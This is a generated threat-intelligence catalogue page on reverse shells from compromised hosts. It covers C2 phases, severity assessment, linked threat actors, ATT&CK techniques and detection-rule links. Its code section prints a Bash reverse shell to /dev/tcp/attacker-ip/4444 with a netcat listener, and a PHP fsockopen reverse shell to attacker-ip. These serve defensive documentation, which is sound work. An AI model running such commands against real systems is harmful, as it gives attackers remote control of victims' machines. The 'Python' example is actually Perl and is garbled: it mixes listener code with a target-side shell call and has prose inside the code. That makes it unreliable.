[Catalogue](../README.md) / [Threat vectors](README.md)

# Reverse shell or remote session from compromised host

*Threat vector · `threat::1.0` · version 3 · modified 2025-02-07 · TLP:CLEAR*

### Threat vector
A reverse shell is a technique that refers to a situation
where adversaries, who have successfully compromised a system,
establish a connection to their own system or server.
This connection allows the adversaries to gain remote access 
and control over the compromised system, enabling them to 
execute commands and perform malicious actions.  

### Command&Control phases
Below are the phases of how a reverse shell works:  

- System compromise: the adversaries must succeed in compromising
  the security of the system. This may involve exploiting vulnerabilities
  in the software, misconfiguration, tricking the user into running a 
  malicious program, or via other ways.  

- Establishing a reverse connection: Once the system has been compromised,
  the adversaries set up a reverse connection from the compromised system
  to their own. This is often done using a malicious application or script
  that runs on the compromised system and communicates with a server controlled 
  by adversaries.  

- Remote control: With the reverse connection established, adversaries can
  have full or partial access and control over the compromised system. This 
  allows them to execute commands, manipulate files, steal information, install
  additional malware, modify configurations and perform other actions according 
  to their goals.  

### Code examples of reverse shells:

#### Example 1 - Bash
      
  Start a listener on the attackers machine
  `nc -nlvp 4444`

  On the target machine, use Bash to establish a connection back to the listener
  `bash -i >& /dev/tcp/attacker-ip/4444 0>&1`

  This code assumes that the attacker has started a listener on their machine using
  the nc (netcat) utility, which is listening on a specified port (in this case, 4444). 
  The second line of code, which is executed on the target machine, uses Bash to open
  a connection back to the listener and establish a command shell. 

#### Example 2 - PHP

  The attacker establishes a command shell on a remote machine by exploiting a
  vulnerability in the target system and using PHP, a server-side scripting language,
  to execute commands on the target machine:

```
  <?php
  // Start a listener on the attacker's machine
  $sock=fsockopen("attacker-ip", 4444);
  exec("/bin/sh -i <&3 >&3 2>&3");
  ?>
```

The PHP code uses the fsockopen() function to open a connection to the listener and
the exec() function to execute the /bin/sh shell and redirect its input, output, and
error streams to the connection with the listener.

#### Example 3 - Python

This code example can be used to establish a command shell on a remote machine.

Start a listener on the attackers machine
```
  use IO::Socket;
  $|=1;
  $socket = new IO::Socket::INET (
      LocalHost => '0.0.0.0',
      LocalPort => '4444',
      Proto => 'tcp',
      Listen => 1,
      Reuse => 1
  );

  Wait for a connection from the target machine
  $new_socket = $socket->accept();

  Open a command shell on the target machine
  system("/bin/sh -i <&3 >&3 2>&3");

  Close the connection
  $new_socket->close();
```

| Property | Value |
| --- | --- |
| Criticality | High |
| Severity | Significant incident |
| Kill chain | Command & Control |
| Surface | Windows, Linux, Azure, AWS, Windows::Desktop, Virtualisation::VMware ESXi, Web Servers |
| Actors | APT29, APT32, [Enterprise] APT37, APT37, FIN6, FIN7, Fox Kitten, APT15, OilRig, Whitefly |
| ATT&CK | [`T1071.001`](https://attack.mitre.org/techniques/T1071/001) Application Layer Protocol: Web Protocols<br>[`T1571`](https://attack.mitre.org/techniques/T1571) Non-Standard Port<br>[`T1572`](https://attack.mitre.org/techniques/T1572) Protocol Tunneling<br>[`T1059`](https://attack.mitre.org/techniques/T1059) Command and Scripting Interpreter |
| Detection coverage | None |

> [!WARNING]
> No detection objective addresses this threat vector yet.

**On this page:** [Assessment](#assessment) · [Surface](#surface) · [Actors](#actors) · [ATT&CK techniques](#attck-techniques) · [Metadata](#metadata)

## Assessment

**Criticality: High**. A High priority incident is likely to result in a demonstrable impact to public health or safety, national security, economic security, foreign relations, civil liberties, or public confidence.

**Terrain:** Adversaries need way to initiate the reverse-shell 
connection on the victim host either through vulnerability 
exploitation, social engineering, or by other means.

**Kill chain** (phase 8 of 18, stage Initial Foothold): … Persistence → Defense Evasion → **Command & Control** → Pivoting → Discovery …

```mermaid
flowchart TB
    accTitle: Kill-chain position
    accDescr: The threat's own phase, and the phases of the threats chained to it.
    subgraph lane1["Initial Foothold"]
        direction LR
        kc1(["Reconnaissance"])
        kc2(["Weaponization"])
        kc3(["Delivery"])
        kc4(["Social Engineering"])
        kc5(["Exploitation"])
        kc6(["Persistence"])
        kc7(["Defense Evasion"])
        kc8(["Command & Control<br>this threat"])
    end
    subgraph lane2["Network Propagation"]
        direction LR
        kc9(["Pivoting"])
        kc10(["Discovery"])
        kc11(["Privilege Escalation"])
        kc12(["Execution"])
        kc13(["Credential Access"])
        kc14(["Lateral Movement"])
    end
    subgraph lane3["Action on Objectives"]
        direction LR
        kc15(["Collection"])
        kc16(["Exfiltration"])
        kc17(["Impact"])
        kc18(["Objectives"])
    end
    kc1 --> kc2
    kc2 --> kc3
    kc3 --> kc4
    kc4 --> kc5
    kc5 --> kc6
    kc6 --> kc7
    kc7 --> kc8
    kc9 --> kc10
    kc10 --> kc11
    kc11 --> kc12
    kc12 --> kc13
    kc13 --> kc14
    kc15 --> kc16
    kc16 --> kc17
    kc17 --> kc18
    lane1 --> lane2 --> lane3
    classDef phase fill:#f9fafb,stroke:#d0d5dd,color:#475467
    classDef focus stroke-width:3px
    class kc1,kc2,kc3,kc4,kc5,kc6,kc7,kc8,kc9,kc10,kc11,kc12,kc13,kc14,kc15,kc16,kc17,kc18 phase
    class kc8 focus
    classDef current fill:#eff8ff,stroke:#1570ef,color:#102a56,stroke-width:3px
    class kc8 current
    style lane1 fill:transparent,stroke:#98a2b3,stroke-dasharray:4 4
    style lane2 fill:transparent,stroke:#98a2b3,stroke-dasharray:4 4
    style lane3 fill:transparent,stroke:#98a2b3,stroke-dasharray:4 4
```

*Shapes:* stadium = kill-chain phase; bold outline = this page. *Colours:* blue = this threat vector.

| Dimension | Assessment | Description |
| --- | --- | --- |
| Severity | Significant incident | A cyber attack which has a serious impact on a large organisation or on wider / local government, or which poses a considerable risk to central government or (inter)national essential services. |
| Impact | Impairement<br>Data Breach<br>Reputational Damages | Incapacitation of a particular key system that will cause disruptions in day-to-day operations, and eventually service delivery.<br>Non-public information has been accessed from the outside, and successfully extracted.<br>Damages to the organization public view may be achieved by using directly the access gained, or indirectly with data gathered. |
| Leverage | Repudiation<br>Infrastructure Compromise<br>Information Disclosure<br>Elevation of privilege<br>Dwelling<br>Modify configuration | Threat action aimed at performing prohibited operations in a system that lacks the ability to trace the operations.<br>The compromised target is likely to be used to further expand the sphere of influence of the attacker and allow more potent vectors to be executed.<br>Threat action intending to read a file that one was not granted access to, or to read data in transit.<br>Capacity to augment leverage over the target system by upgrading the compromised access rights<br>Active or passive extended presence in the target, which performs adversarial operations continuously.<br>Modify configuration or services |
| Viability | Likely | Probable (probably) - 55-80% |
| Kill chain | Command & Control | Techniques that allow attackers to communicate with controlled systems within a target network. |

## Surface

| Surface | Description |
| --- | --- |
| Windows | Microsoft Windows operating systems (all versions) |
| Linux | Linux-based operating systems (all distributions) |
| Azure | Microsoft Azure cloud platform |
| AWS | Amazon Web Services cloud platform |
| Windows::Desktop | Microsoft Windows desktop editions |
| Virtualisation::VMware ESXi | Broadcom VMware ESXi bare-metal Type 1 hypervisor |
| Web Servers | HTTP servers and reverse proxies |

## Actors

| Actor | ID | Source | Description |
| --- | --- | --- | --- |
| APT29 | `misp::b2056ff0-00b9-482e-b11c-c771daa5f28a` | misp | A 2015 report by F-Secure describe APT29 as: 'The Dukes are a well-resourced, highly dedicated and organized cyberespionage group that we believe has been working for the Russian Federation since at least 2008 to collect intelligence in… |
| APT32 | `misp::aa29ae56-e54b-47a2-ad16-d3ab0242d5d7` | misp | Cyber espionage actors, now designated by FireEye as APT32 (OceanLotus Group), are carrying out intrusions into private sector companies across multiple industries and have also targeted foreign governments, dissidents, and journalists. |
| [[Enterprise] APT37](https://attack.mitre.org/groups/G0067)<br>*also InkySquid, ScarCruft, Reaper, Group123 and 2 more* | `att&ck::G0067` | att&ck | [APT37](https://attack.mitre.org/groups/G0067) is a North Korean state-sponsored cyber espionage group that has been active since at least 2012. |
| APT37 | `misp::50cd027f-df14-40b2-aa22-bf5de5061163` | misp | APT37 has likely been active since at least 2012 and focuses on targeting the public and private sectors primarily in South Korea. |
| FIN6 | `misp::647894f6-1723-4cba-aba4-0ef0966d5302` | misp | FIN is a group targeting financial assets including assets able to do financial transaction including PoS. |
| FIN7 | `misp::00220228-a5a4-4032-a30d-826bb55aa3fb` | misp | Groups targeting financial organizations or people with significant financial assets. |
| Fox Kitten | `misp::bfb0bc20-5bdf-47ff-b07f-dbd9a3cb9772` | misp | PIONEER KITTEN is an Iran-based adversary that has been active since at least 2017 and has a suspected nexus to the Iranian government. |
| APT15 | `misp::3501fbf2-098f-47e7-be6a-6b0ff5742ce8` | misp | This threat actor uses phishing techniques to compromise the networks of foreign ministries of European countries for espionage purposes. |
| OilRig | `misp::42be2a84-5a5c-4c6d-9864-3f09d75bb0ba` | misp | OilRig is an Iranian threat group operating primarily in the Middle East by targeting organizations in this region that are in a variety of different industries; however, this group has occasionally targeted organizations outside of the… |
| Whitefly | `misp::943f490e-ac7f-40fe-b6f3-33e2623649d2` | misp | In July 2018, an attack on Singapore’s largest public health organization, SingHealth, resulted in a reported 1.5 million patient records being stolen. |

## ATT&CK techniques

| Technique | Name | Tactics | Detected by | Summary |
| --- | --- | --- | --- | --- |
| [`T1059`](https://attack.mitre.org/techniques/T1059) | Command and Scripting Interpreter | Execution | [RBA_RR - WIN base64 encoded powershell payload](../rules/rba-rr-win-base64-encoded-powershell-payload.md)<br>[Shai-Hulud Anomalous npm Package Publish from Non-Baseline Identity](../rules/shai-hulud-anomalous-npm-package-publish-from-non-baseline-identity.md)<br>[Shai-Hulud Bulk Credential-Candidate File Access on Developer Hosts](../rules/shai-hulud-bulk-credential-candidate-file-access-on-developer-hosts.md)<br>[Shai-Hulud Developer Secret-File Access Followed by Outbound Egress](../rules/shai-hulud-developer-secret-file-access-followed-by-outbound-egress.md)<br>[Shai-Hulud Known On-Disk and Network Indicator Match](../rules/shai-hulud-known-on-disk-and-network-indicator-match.md)<br>[Shai-Hulud Large Encoded Payload in Outbound HTTP from Developer or Build Hosts](../rules/shai-hulud-large-encoded-payload-in-outbound-http-from-developer-or-build-hosts.md)<br>[Shai-Hulud Package Manager Install Spawning Suspicious Child Processes](../rules/shai-hulud-package-manager-install-spawning-suspicious-child-processes.md)<br>[Shai-Hulud Unexpected GitHub Repository or Workflow Creation](../rules/shai-hulud-unexpected-github-repository-or-workflow-creation.md) | Adversaries may abuse command and script interpreters to execute commands, scripts, or binaries. |
| [`T1071.001`](https://attack.mitre.org/techniques/T1071/001) | Application Layer Protocol: Web Protocols | Command and Control | [Shai-Hulud Anomalous npm Package Publish from Non-Baseline Identity](../rules/shai-hulud-anomalous-npm-package-publish-from-non-baseline-identity.md)<br>[Shai-Hulud Bulk Credential-Candidate File Access on Developer Hosts](../rules/shai-hulud-bulk-credential-candidate-file-access-on-developer-hosts.md)<br>[Shai-Hulud Developer Secret-File Access Followed by Outbound Egress](../rules/shai-hulud-developer-secret-file-access-followed-by-outbound-egress.md)<br>[Shai-Hulud Known On-Disk and Network Indicator Match](../rules/shai-hulud-known-on-disk-and-network-indicator-match.md)<br>[Shai-Hulud Large Encoded Payload in Outbound HTTP from Developer or Build Hosts](../rules/shai-hulud-large-encoded-payload-in-outbound-http-from-developer-or-build-hosts.md)<br>[Shai-Hulud Package Manager Install Spawning Suspicious Child Processes](../rules/shai-hulud-package-manager-install-spawning-suspicious-child-processes.md)<br>[Shai-Hulud Unexpected GitHub Repository or Workflow Creation](../rules/shai-hulud-unexpected-github-repository-or-workflow-creation.md) | Adversaries may communicate using application layer protocols associated with web traffic to avoid detection/network filtering by blending in with existing traffic. |
| [`T1571`](https://attack.mitre.org/techniques/T1571) | Non-Standard Port | Command and Control | *No rule* | Adversaries may communicate using a protocol and port pairing that are typically not associated (for example, HTTPS over port 8088 or port 587 as opposed to the traditional port 443). |
| [`T1572`](https://attack.mitre.org/techniques/T1572) | Protocol Tunneling | Command and Control | *No rule* | Adversaries may tunnel network communications to and from a victim system within a separate protocol to avoid detection/network filtering and/or enable access to otherwise unreachable systems. |

## Metadata

| Field | Value |
| --- | --- |
| UUID | `157710ff-962d-4fa3-a516-ac5883f2d5ef` |
| Schema | `threat::1.0` |
| Version | `3` |
| Created | `2023-09-27` |
| Modified | `2025-02-07` |
| TLP | clear (`TLP:CLEAR`) |
| Organisation | EC DIGIT CSOC (`56b0a0f0-b0bc-47d9-bb46-02f80ae2065a`) |

<!-- Generated by opentide (opentide generate docs). Edit the object's YAML instead: this page is rewritten on every run. -->
